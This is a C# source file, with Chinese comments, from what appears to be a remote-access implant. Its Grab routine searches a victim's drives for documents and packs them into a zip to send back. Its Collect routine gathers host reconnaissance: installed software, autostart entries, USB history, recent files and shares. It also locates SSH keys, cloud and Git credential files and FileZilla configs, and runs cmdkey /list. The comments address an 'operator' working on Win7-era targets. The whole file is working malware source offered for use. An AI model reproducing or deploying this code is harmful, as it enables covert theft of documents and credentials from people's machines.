//
// 情报收集与批量打包（C# 原生轨）
//
// 独立成文件：与传输、密码学完全解耦，只依赖 .NET 基础库。
//
// 不用 System.IO.Compression.ZipFile：它在 .NET 4.5 才进框架，而本轨承诺
// 「Win7 起零安装」，必须兼容只装了 .NET 2.0/3.5 的机器。改用 DeflateStream
// （.NET 2.0 起就在 System.dll 里）+ 手写 ZIP 容器，代价是一百来行结构体
// 拼装，收益是目标机不需要任何额外运行时。
//
// 语言版本限制：csc 4.0 只支持 C# 5，禁用 async/await、字符串插值、nameof、
// 表达式体成员、?? 复合赋值。

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Text;
using Microsoft.Win32;

namespace Yj
{
    // ================================================================ ZIP ==
    /// <summary>最小 ZIP 写入器：只支持 deflate 与 store，够用即可。</summary>
    public class ZipWriter : IDisposable
    {
        class Entry
        {
            public string Name;
            public uint Crc;
            public long CSize;
            public long USize;
            public uint Offset;
            public ushort Method;
            public ushort DosTime;
            public ushort DosDate;
        }

        readonly Stream _out;
        readonly List<Entry> _entries = new List<Entry>();
        readonly uint[] _crcTable = new uint[256];
        bool _done;

        public ZipWriter(Stream output)
        {
            _out = output;
            for (uint i = 0; i < 256; i++)
            {
                uint c = i;
                for (int k = 0; k < 8; k++)
                    c = ((c & 1) != 0) ? (0xEDB88320u ^ (c >> 1)) : (c >> 1);
                _crcTable[i] = c;
            }
        }

        uint Crc32(byte[] data, int len)
        {
            uint c = 0xFFFFFFFFu;
            for (int i = 0; i < len; i++)
                c = _crcTable[(c ^ data[i]) & 0xFF] ^ (c >> 8);
            return c ^ 0xFFFFFFFFu;
        }

        static ushort[] DosStamp(DateTime t)
        {
            if (t.Year < 1980) t = new DateTime(1980, 1, 1);
            ushort d = (ushort)(((t.Year - 1980) << 9) | (t.Month << 5) | t.Day);
            ushort tm = (ushort)((t.Hour << 11) | (t.Minute << 5) | (t.Second / 2));
            return new ushort[] { tm, d };
        }

        void W(byte[] b) { _out.Write(b, 0, b.Length); }
        void W16(ushort v) { W(new byte[] { (byte)(v & 0xFF), (byte)(v >> 8) }); }
        void W32(uint v)
        {
            W(new byte[] { (byte)(v & 0xFF), (byte)((v >> 8) & 0xFF),
                           (byte)((v >> 16) & 0xFF), (byte)((v >> 24) & 0xFF) });
        }

        /// <summary>添加一个文件。compress=false 时直接存储（已压缩内容如 jpg/exe）。</summary>
        public void Add(string name, byte[] data, bool compress)
        {
            name = name.Replace('\\', '/').TrimStart('/');
            byte[] nameBytes = Encoding.UTF8.GetBytes(name);
            ushort[] stamp = DosStamp(DateTime.Now);

            // ZIP 的 EOCD 用 16 位字段记录条目总数（不含 ZIP64），超过 65535
            // 时 (ushort)_entries.Count 静默截断，中央目录记录数与 EOCD 声明
            // 不符，服务端解压报「中央目录损坏」或被 7z 判为非法包。
            // Grab 的 maxBytes 只限体积，匹配到的若都是 1KB 以下的小文件
            // （配置、快捷方式、碎片日志），条目数可轻易破 6.5 万。
            if (_entries.Count >= 65534)
                throw new InvalidOperationException(
                    "zip 条目数达到上限 65534（不含 ZIP64），请缩小 max_mb 或分批 grab");

            var e = new Entry();
            e.Name = name;
            e.Crc = Crc32(data, data.Length);
            e.USize = data.Length;
            e.DosTime = stamp[0];
            e.DosDate = stamp[1];
            e.Method = compress ? (ushort)8 : (ushort)0;
            e.Offset = (uint)_out.Position;

            byte[] payload = data;
            if (compress && data.Length > 64)
            {
                var ms = new MemoryStream();
                using (var ds = new DeflateStream(ms, CompressionMode.Compress, true))
                {
                    ds.Write(data, 0, data.Length);
                }
                byte[] packed = ms.ToArray();
                // 压缩后反而更大就不用压缩（小文件常见）
                if (packed.Length < data.Length) payload = packed;
                else e.Method = 0;
            }
            else
            {
                e.Method = 0;
            }
            e.CSize = payload.Length;

            W32(0x04034b50);
            W16(20);
            W16((ushort)(0x0800));               // 文件名 UTF-8
            W16(e.Method);
            W16(e.DosTime);
            W16(e.DosDate);
            W32(e.Crc);
            W32((uint)e.CSize);
            W32((uint)e.USize);
            W16((ushort)nameBytes.Length);
            W16(0);
            W(nameBytes);
            W(payload);

            _entries.Add(e);
        }

        public void Finish()
        {
            if (_done) return;
            _done = true;
            uint cdStart = (uint)_out.Position;

            foreach (Entry e in _entries)
            {
                byte[] nameBytes = Encoding.UTF8.GetBytes(e.Name);
                W32(0x02014b50);
                W16(20);                          // version made by
                W16(20);                          // version needed
                W16(0x0800);
                W16(e.Method);
                W16(e.DosTime);
                W16(e.DosDate);
                W32(e.Crc);
                W32((uint)e.CSize);
                W32((uint)e.USize);
                W16((ushort)nameBytes.Length);
                W16(0);                           // extra
                W16(0);                           // comment
                W16(0);                           // disk
                W16(0);                           // internal attrs
                W32(0x20);                        // external attrs: archive
                W32(e.Offset);
                W(nameBytes);
            }

            uint cdSize = (uint)_out.Position - cdStart;
            W32(0x06054b50);
            W16(0);
            W16(0);
            W16((ushort)_entries.Count);
            W16((ushort)_entries.Count);
            W32(cdSize);
            W32(cdStart);
            W16(0);
            _out.Flush();
        }

        public int Count { get { return _entries.Count; } }

        public void Dispose()
        {
            try { Finish(); } catch (Exception) { }
        }
    }

    // ============================================================== 工具 ==
    public static class Recon
    {
        /// <summary>简单通配符匹配，支持 * 与 ?，大小写不敏感。</summary>
        public static bool Wild(string name, string pattern)
        {
            name = name.ToLowerInvariant();
            pattern = pattern.ToLowerInvariant().Trim();
            if (pattern.Length == 0) return false;
            int n = 0, p = 0, starN = -1, starP = -1;
            while (n < name.Length)
            {
                if (p < pattern.Length && (pattern[p] == '?' || pattern[p] == name[n]))
                {
                    n++; p++;
                }
                else if (p < pattern.Length && pattern[p] == '*')
                {
                    starP = p; starN = n; p++;
                }
                else if (starP >= 0)
                {
                    p = starP + 1; n = ++starN;
                }
                else return false;
            }
            while (p < pattern.Length && pattern[p] == '*') p++;
            return p == pattern.Length;
        }

        static string Esc(string s) { return Util.JsonEscape(s); }

        static void JObj(StringBuilder sb, string k, string v)
        {
            sb.Append("\"").Append(k).Append("\":\"").Append(Esc(v)).Append("\"");
        }

        // ------------------------------------------------------------ grab --
        /// <summary>
        /// 按 glob 批量打包成 zip 并回传。
        /// args: patterns（分号分隔）root（默认 cwd）max_mb（默认 50）depth（默认 6）
        /// </summary>
        public static void Grab(string cwd, Dictionary<string, object> args,
                                Executor.EmitFn emit)
        {
            string raw = Str(args, "patterns", "*.txt;*.doc;*.docx;*.xls;*.xlsx;*.pdf");
            var pats = new List<string>();
            foreach (string p in raw.Split(';'))
                if (p.Trim().Length > 0) pats.Add(p.Trim());

            string root = Str(args, "root", "");
            if (root.Length == 0) root = cwd;
            if (!Directory.Exists(root))
            {
                emit(Encoding.UTF8.GetBytes("根目录不存在: " + root + "\n"), true, 3);
                return;
            }
            long maxBytes = (long)(Num(args, "max_mb", 50) * 1048576.0);
            int maxDepth = (int)Num(args, "depth", 6);

            var skip = new Dictionary<string, bool>();
            string[] skips = { "windows", "windows.old", "$recycle.bin",
                               "system volume information", "node_modules",
                               "__pycache__", ".git", "program files",
                               "program files (x86)", "appdata" };
            foreach (string s in skips) skip[s] = true;

            string rootFull = Path.GetFullPath(root).TrimEnd('\\');
            int baseDepth = rootFull.Split('\\').Length;

            var hits = new List<string>();
            long total = 0;
            bool truncated = false;
            // 截断原因要分开记：体积截断（正常）与扫描截断（异常）。
            // 合成一个布尔值时操作员分不清「文件太多装不下」和
            // 「目录太大扫不完」，前者可以调 max_mb 重试，后者只能换 root。
            string truncReason = "";
            int scanned = 0;
            int maxFiles = (int)Num(args, "max_files", 50000);

            // 硬上限：Grab 的 truncated 只在体积超限时置位，而 total 只累加
            // 「匹配 pattern 且非 0 字节且 ≤64MB」的文件。root 下全是 0 字节
            // 文件、或全不匹配 pattern、或全部超 64MB 被跳过时，total 恒为 0、
            // truncated 永不置位，循环唯一退出条件就是遍历完整棵目录树。
            // skip 表只挡了 10 个常见目录名，用户目录下的海量缓存目录不在其中：
            // grab root=C:\Users\x patterns=*.docx 在空盘上会遍历数万目录、
            // 数十万文件，task 线程持续占用且全程无 emit，表现为任务挂起、
            // 无进度、无超时。
            const int MAX_SCAN = 200000;
            var scanClock = Stopwatch.StartNew();
            const int MAX_SECONDS = 120;

            var stack = new Stack<string>();
            stack.Push(rootFull);
            while (stack.Count > 0 && !truncated)
            {
                if (scanned >= MAX_SCAN)
                {
                    truncated = true;
                    truncReason = "扫描文件数达到上限 " + MAX_SCAN;
                    break;
                }
                if (scanClock.Elapsed.TotalSeconds > MAX_SECONDS)
                {
                    truncated = true;
                    truncReason = "扫描耗时超过 " + MAX_SECONDS + " 秒";
                    break;
                }

                string dir = stack.Pop();
                int depth = dir.TrimEnd('\\').Split('\\').Length - baseDepth;
                if (depth >= maxDepth) continue;

                string[] subs;
                string[] files;
                try
                {
                    subs = Directory.GetDirectories(dir);
                    files = Directory.GetFiles(dir);
                }
                catch (Exception) { continue; }

                foreach (string f in files)
                {
                    scanned++;
                    string fn = Path.GetFileName(f);
                    bool match = false;
                    foreach (string p in pats)
                        if (Wild(fn, p)) { match = true; break; }
                    if (!match) continue;
                    try
                    {
                        var fi = new FileInfo(f);
                        long sz = fi.Length;
                        if (sz == 0 || sz > 64L * 1048576) continue;
                        if (total + sz > maxBytes)
                        {
                            truncated = true;
                            truncReason = "体积达到上限 " + (maxBytes / 1048576) + " MB";
                            break;
                        }
                        if (hits.Count >= maxFiles)
                        {
                            truncated = true;
                            truncReason = "文件数达到上限 " + maxFiles;
                            break;
                        }
                        hits.Add(f);
                        total += sz;
                    }
                    catch (Exception) { }
                }
                foreach (string s in subs)
                {
                    string nm = Path.GetFileName(s).ToLowerInvariant();
                    if (skip.ContainsKey(nm)) continue;
                    if (nm.StartsWith(".")) continue;
                    stack.Push(s);
                }
            }

            if (hits.Count == 0)
            {
                emit(Encoding.UTF8.GetBytes(
                    "未找到匹配 " + raw + " 的文件（root=" + root + "）\n"), true, 3);
                return;
            }

            string outPath = Path.Combine(Path.GetTempPath(),
                "yj_grab_" + DateTime.UtcNow.Ticks + ".zip");
            int added = 0;
            long packed = 0;
            try
            {
                using (var fs = new FileStream(outPath, FileMode.Create, FileAccess.Write))
                using (var zw = new ZipWriter(fs))
                {
                    foreach (string f in hits)
                    {
                        try
                        {
                            // 单个文件超过 8MB 时跳过。
                            // File.ReadAllBytes 把整个文件读进内存，ZipWriter.Add
                            // 内部还要再做一次 MemoryStream + DeflateStream +
                            // ToArray，不可压缩文件（exe/jpg/zip）峰值约为原始
                            // 大小的 3 倍。32 位目标机上 .NET 进程地址空间本就
                            // 紧张（已加载 CLR、GDI+、可能的注入模块），grab 一个
                            // 装满大文件的目录峰值可轻易破 200MB，触发
                            // OutOfMemoryException，而 OOM 之后进程状态已不可靠，
                            // 后续任务全部受影响。8MB 以上用 download 单独拉。
                            var fi0 = new FileInfo(f);
                            if (fi0.Length > 8L * 1048576)
                            {
                                emit(Encoding.UTF8.GetBytes(
                                    "[跳过] " + f + " (" + (fi0.Length / 1048576) + "MB，超过单文件 8MB 上限，请用 download 单独拉取)\n"),
                                    false, 0);
                                continue;
                            }
                            byte[] data = File.ReadAllBytes(f);
                            string rel = f.Substring(rootFull.Length).TrimStart('\\');
                            zw.Add(rel, data, true);
                            added++;
                        }
                        catch (Exception) { }
                    }
                    zw.Finish();
                }
                packed = new FileInfo(outPath).Length;
            }
            catch (Exception ex)
            {
                // 打包失败必须删掉半截 zip：否则 %TEMP% 里留下一个
                // 永远没人清理的孤儿文件，反复失败会累积到占满磁盘。
                try { if (File.Exists(outPath)) File.Delete(outPath); } catch (Exception) { }
                emit(Encoding.UTF8.GetBytes("打包失败: " + ex.Message + "\n"), true, 3);
                return;
            }

            var sb = new StringBuilder();
            sb.Append("{\"zip\":\"").Append(Esc(outPath))
              .Append("\",\"count\":").Append(added)
              .Append(",\"bytes\":").Append(packed)
              .Append(",\"scanned\":").Append(scanned)
              .Append(",\"truncated\":").Append(truncated ? "true" : "false");
            if (truncReason.Length > 0)
                sb.Append(",\"trunc_reason\":\"").Append(Esc(truncReason)).Append("\"");
            sb.Append(",\"root\":\"").Append(Esc(rootFull))
              .Append("\",\"patterns\":\"").Append(Esc(raw)).Append("\"}\n");
            emit(Encoding.UTF8.GetBytes(sb.ToString()), true, 0);
        }

        static string Str(Dictionary<string, object> a, string k, string dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                string s = v.ToString();
                if (s.Length > 0) return s;
            }
            return dflt;
        }

        static double Num(Dictionary<string, object> a, string k, double dflt)
        {
            object v;
            if (a != null && a.TryGetValue(k, out v) && v != null)
            {
                try { return Convert.ToDouble(v); }
                catch (Exception) { }
            }
            return dflt;
        }

        // --------------------------------------------------------- collect --
        /// <summary>
        /// 情报收集。scope: basic | all | creds
        /// 输出单个 JSON 对象，字段按 scope 裁剪。
        /// </summary>
        public static void Collect(string cwd, Dictionary<string, object> args,
                                   Executor.EmitFn emit)
        {
            string scope = Str(args, "scope", "all").ToLowerInvariant();
            bool basic = scope == "basic" || scope == "all" || scope == "creds";
            bool full = scope == "all";
            bool creds = scope == "creds" || scope == "all";

            // 每段独立构造再 join，避免按 scope 裁剪时留下尾部逗号。
            // （之前 basic 段写死 "}," 收尾，scope=basic 时 JSON 非法。）
            var parts = new List<string>();

            if (basic)
            {
                var b = new StringBuilder();
                b.Append("\"basic\":{");
                b.Append("\"hostname\":\"").Append(Esc(Environment.MachineName)).Append("\",");
                b.Append("\"username\":\"").Append(Esc(Environment.UserName)).Append("\",");
                b.Append("\"domain\":\"").Append(Esc(Environment.UserDomainName)).Append("\",");
                b.Append("\"os\":\"").Append(Esc(OsName())).Append("\",");
                b.Append("\"arch\":\"").Append(Environment.Is64BitOperatingSystem ? "x86_64" : "x86").Append("\",");
                b.Append("\"pid\":").Append(Process.GetCurrentProcess().Id).Append(",");
                b.Append("\"runtime\":\".NET ").Append(Environment.Version).Append("\",");
                b.Append("\"cwd\":\"").Append(Esc(cwd)).Append("\",");
                b.Append("\"self\":\"").Append(Esc(Executor.Self())).Append("\",");
                b.Append("\"admin\":").Append(IsAdmin() ? "true" : "false").Append(",");
                b.Append("\"uptime_sec\":").Append(UptimeSec()).Append(",");
                b.Append("\"tz\":\"").Append(Esc(TimeZoneInfo.Local.DisplayName)).Append("\",");
                b.Append("\"ips\":[");
                bool firstIp = true;
                foreach (string ip in AllIps())
                {
                    if (!firstIp) b.Append(",");
                    firstIp = false;
                    b.Append("\"").Append(Esc(ip)).Append("\"");
                }
                b.Append("]}");
                parts.Add(b.ToString());
            }

            if (full)
            {
                var f = new StringBuilder();
                f.Append("\"software\":");
                AppendList(f, Software());
                f.Append(",\"autostart\":");
                AppendList(f, Autostart());
                f.Append(",\"services\":");
                AppendList(f, Services());
                f.Append(",\"usb_history\":");
                AppendList(f, UsbHistory());
                f.Append(",\"recent_docs\":");
                AppendList(f, RecentDocs());
                f.Append(",\"shares\":");
                AppendList(f, Shares());
                f.Append(",\"drives\":");
                AppendList(f, Drives());
                parts.Add(f.ToString());
            }

            if (creds)
            {
                var c = new StringBuilder();
                c.Append("\"creds\":{");
                c.Append("\"ssh_keys\":");
                AppendList(c, SshKeys());
                c.Append(",\"configs\":");
                AppendList(c, CredFiles());
                c.Append(",\"cmdkey\":\"").Append(Esc(Util.RunCapture(
                    "cmdkey.exe", "/list", 8000))).Append("\"");
                c.Append(",\"advanced\":").Append(CredsExtra.AdvancedJson());
                c.Append("}");
                parts.Add(c.ToString());
            }

            var sb = new StringBuilder();
            sb.Append("{\n");
            for (int i = 0; i < parts.Count; i++)
            {
                if (i > 0) sb.Append(",\n");
                sb.Append(parts[i]);
            }
            sb.Append("\n}\n");
            emit(Encoding.UTF8.GetBytes(sb.ToString()), true, 0);
        }

        static void AppendList(StringBuilder sb, List<string> items)
        {
            sb.Append("[");
            for (int i = 0; i < items.Count; i++)
            {
                if (i > 0) sb.Append(",");
                sb.Append("\"").Append(Esc(items[i])).Append("\"");
            }
            sb.Append("]");
        }

        static string OsName()
        {
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(
                    @"SOFTWARE\Microsoft\Windows NT\CurrentVersion"))
                {
                    if (k != null)
                    {
                        string p = Convert.ToString(k.GetValue("ProductName"));
                        string d = Convert.ToString(k.GetValue("DisplayVersion"));
                        string b = Convert.ToString(k.GetValue("CurrentBuild"));
                        if (p != null && p.Length > 0)
                            return p + (d != null && d.Length > 0 ? " " + d : "") +
                                   (b != null && b.Length > 0 ? " (build " + b + ")" : "");
                    }
                }
            }
            catch (Exception) { }
            return Environment.OSVersion.ToString();
        }

        static bool IsAdmin()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var p = new System.Security.Principal.WindowsPrincipal(id);
                return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch (Exception) { return false; }
        }

        static long UptimeSec()
        {
            try { return (long)(DateTime.Now - DateTime.Now.AddMilliseconds(
                -Environment.TickCount)).TotalSeconds; }
            catch (Exception) { return 0; }
        }

        static List<string> AllIps()
        {
            var list = new List<string>();
            try
            {
                foreach (System.Net.NetworkInformation.NetworkInterface ni in
                         System.Net.NetworkInformation.NetworkInterface.GetAllNetworkInterfaces())
                {
                    if (ni.OperationalStatus !=
                        System.Net.NetworkInformation.OperationalStatus.Up) continue;
                    foreach (System.Net.NetworkInformation.UnicastIPAddressInformation ua in
                             ni.GetIPProperties().UnicastAddresses)
                    {
                        string ip = ua.Address.ToString();
                        if (ip.Contains(":")) continue;
                        list.Add(ip);
                    }
                }
            }
            catch (Exception) { }
            if (list.Count == 0)
            {
                string p = Util.PrimaryIp();
                if (p.Length > 0) list.Add(p);
            }
            return list;
        }

        static List<string> Software()
        {
            var list = new List<string>();
            string[] roots = {
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall",
                @"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall",
            };
            RegistryKey[] hives = { Registry.LocalMachine, Registry.CurrentUser };
            foreach (RegistryKey hive in hives)
            {
                foreach (string r in roots)
                {
                    try
                    {
                        using (RegistryKey k = hive.OpenSubKey(r))
                        {
                            if (k == null) continue;
                            foreach (string sub in k.GetSubKeyNames())
                            {
                                try
                                {
                                    using (RegistryKey sk = k.OpenSubKey(sub))
                                    {
                                        if (sk == null) continue;
                                        string name = Convert.ToString(sk.GetValue("DisplayName"));
                                        if (name == null || name.Trim().Length == 0) continue;
                                        string ver = Convert.ToString(sk.GetValue("DisplayVersion"));
                                        string pub = Convert.ToString(sk.GetValue("Publisher"));
                                        list.Add(name.Trim() +
                                                 (ver != null && ver.Length > 0 ? " " + ver : "") +
                                                 (pub != null && pub.Length > 0 ? "  [" + pub + "]" : ""));
                                    }
                                }
                                catch (Exception) { }
                            }
                        }
                    }
                    catch (Exception) { }
                }
            }
            list.Sort();
            return list;
        }

        static List<string> Autostart()
        {
            var list = new List<string>();
            string[] runs = {
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\Run",
                @"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce",
                @"SOFTWARE\WOW6432Node\Microsoft\Windows\CurrentVersion\Run",
            };
            RegistryKey[] hives = { Registry.LocalMachine, Registry.CurrentUser };
            foreach (RegistryKey hive in hives)
            {
                foreach (string r in runs)
                {
                    try
                    {
                        using (RegistryKey k = hive.OpenSubKey(r))
                        {
                            if (k == null) continue;
                            foreach (string v in k.GetValueNames())
                            {
                                if (v.Length == 0) continue;
                                // 单个值的读取必须独立 try。整个 Run 键共用
                                // 一个外层 catch 的话，只要有一个值抛异常
                                // （REG_MULTI_SZ 结构损坏、REG_LINK 指向失效
                                // 目标、值被并发删除、第三方安全软件用受限 ACL
                                // 保护某项），该键剩余的全部自启动项会一起丢失，
                                // 操作员在已植入后门的机器上排查持久化时会漏掉
                                // 真正的启动项，误判这台机器干净。
                                string val;
                                try { val = Convert.ToString(k.GetValue(v)); }
                                catch (Exception) { val = "<读取失败>"; }
                                list.Add(r.Replace(@"SOFTWARE\", "") + " :: " + v + " = " + val);
                            }
                        }
                    }
                    catch (Exception) { }
                }
            }
            // 启动文件夹
            string[] folders = {
                Environment.GetFolderPath(Environment.SpecialFolder.Startup),
                Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup),
            };
            foreach (string f in folders)
            {
                try
                {
                    if (!Directory.Exists(f)) continue;
                    foreach (string p in Directory.GetFiles(f))
                        list.Add("Startup :: " + Path.GetFileName(p));
                }
                catch (Exception) { }
            }
            return list;
        }

        static List<string> Services()
        {
            var list = new List<string>();
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Services"))
                {
                    if (k == null) return list;
                    foreach (string sub in k.GetSubKeyNames())
                    {
                        try
                        {
                            using (RegistryKey sk = k.OpenSubKey(sub))
                            {
                                if (sk == null) continue;
                                object img = sk.GetValue("ImagePath");
                                if (img == null) continue;
                                object st = sk.GetValue("Start");
                                int start = st == null ? -1 : Convert.ToInt32(st);
                                // 只关心自启动的：0=Boot 1=System 2=Auto
                                if (start != 0 && start != 1 && start != 2) continue;
                                list.Add(sub + "  [start=" + start + "]  " + Convert.ToString(img));
                            }
                        }
                        catch (Exception) { }
                    }
                }
            }
            catch (Exception) { }
            return list;
        }

        static List<string> UsbHistory()
        {
            var list = new List<string>();
            try
            {
                using (RegistryKey k = Registry.LocalMachine.OpenSubKey(
                    @"SYSTEM\CurrentControlSet\Enum\USBSTOR"))
                {
                    if (k == null) return list;
                    foreach (string dev in k.GetSubKeyNames())
                    {
                        try
                        {
                            using (RegistryKey dk = k.OpenSubKey(dev))
                            {
                                if (dk == null) continue;
                                foreach (string inst in dk.GetSubKeyNames())
                                {
                                    try
                                    {
                                        using (RegistryKey ik = dk.OpenSubKey(inst))
                                        {
                                            if (ik == null) continue;
                                            string friendly = Convert.ToString(ik.GetValue("FriendlyName"));
                                            string serial = Convert.ToString(ik.GetValue("ContainerID"));
                                            list.Add(dev + "  " + (friendly ?? "") +
                                                     (serial != null ? "  [" + serial + "]" : ""));
                                        }
                                    }
                                    catch (Exception) { }
                                }
                            }
                        }
                        catch (Exception) { }
                    }
                }
            }
            catch (Exception) { }
            return list;
        }

        static List<string> RecentDocs()
        {
            var list = new List<string>();
            string dir = Path.Combine(Environment.GetFolderPath(
                Environment.SpecialFolder.ApplicationData),
                @"Microsoft\Windows\Recent");
            try
            {
                if (!Directory.Exists(dir)) return list;
                var files = Directory.GetFiles(dir);
                Array.Sort(files);
                int start = Math.Max(0, files.Length - 60);
                for (int i = files.Length - 1; i >= start; i--)
                {
                    try
                    {
                        var fi = new FileInfo(files[i]);
                        list.Add(fi.LastWriteTime.ToString("yyyy-MM-dd HH:mm") +
                                 "  " + fi.Name);
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return list;
        }

        static List<string> Shares()
        {
            var list = new List<string>();
            try
            {
                string o = Util.RunCapture("net.exe", "share", 8000);
                foreach (string line in o.Split('\n'))
                {
                    string t = line.Trim();
                    if (t.Length == 0) continue;
                    if (t.StartsWith("共享名") || t.StartsWith("Share name") ||
                        t.StartsWith("---") || t.StartsWith("命令成功")) continue;
                    list.Add(t);
                }
            }
            catch (Exception) { }
            try
            {
                string o2 = Util.RunCapture("net.exe", "use", 8000);
                foreach (string line in o2.Split('\n'))
                {
                    string t = line.Trim();
                    if (t.Length == 0) continue;
                    if (t.StartsWith("会记录") || t.StartsWith("新连接") ||
                        t.StartsWith("---") || t.StartsWith("命令成功")) continue;
                    list.Add("mapped: " + t);
                }
            }
            catch (Exception) { }
            return list;
        }

        static List<string> Drives()
        {
            var list = new List<string>();
            try
            {
                foreach (DriveInfo d in DriveInfo.GetDrives())
                {
                    try
                    {
                        if (!d.IsReady) { list.Add(d.Name + "  (未就绪)"); continue; }
                        list.Add(d.Name + "  " + d.DriveType + "  " + d.DriveFormat +
                                 "  " + (d.TotalSize / 1048576) + "MB / " +
                                 (d.AvailableFreeSpace / 1048576) + "MB 可用" +
                                 (d.VolumeLabel.Length > 0 ? "  [" + d.VolumeLabel + "]" : ""));
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return list;
        }

        static List<string> SshKeys()
        {
            var list = new List<string>();
            string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string[] cands = { @".ssh\id_rsa", @".ssh\id_ed25519", @".ssh\id_ecdsa",
                               @".ssh\known_hosts", @".ssh\config", @".ssh\authorized_keys" };
            foreach (string c in cands)
            {
                string p = Path.Combine(home, c);
                try
                {
                    if (File.Exists(p))
                    {
                        var fi = new FileInfo(p);
                        list.Add(p + "  (" + fi.Length + " 字节)");
                    }
                }
                catch (Exception) { }
            }
            return list;
        }

        static List<string> CredFiles()
        {
            var list = new List<string>();
            string home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
            string appdata = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
            string[] cands = {
                Path.Combine(home, ".gitconfig"),
                Path.Combine(home, ".git-credentials"),
                Path.Combine(home, ".npmrc"),
                Path.Combine(home, ".pypirc"),
                Path.Combine(home, ".aws\\credentials"),
                Path.Combine(home, ".docker\\config.json"),
                Path.Combine(home, ".kube\\config"),
                Path.Combine(appdata, @"FileZilla\recentservers.xml"),
                Path.Combine(appdata, @"FileZilla\sitemanager.xml"),
                Path.Combine(appdata, @"Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"),
            };
            foreach (string p in cands)
            {
                try
                {
                    if (File.Exists(p))
                    {
                        var fi = new FileInfo(p);
                        list.Add(p + "  (" + fi.Length + " 字节)");
                    }
                }
                catch (Exception) { }
            }
            return list;
        }
    }
}
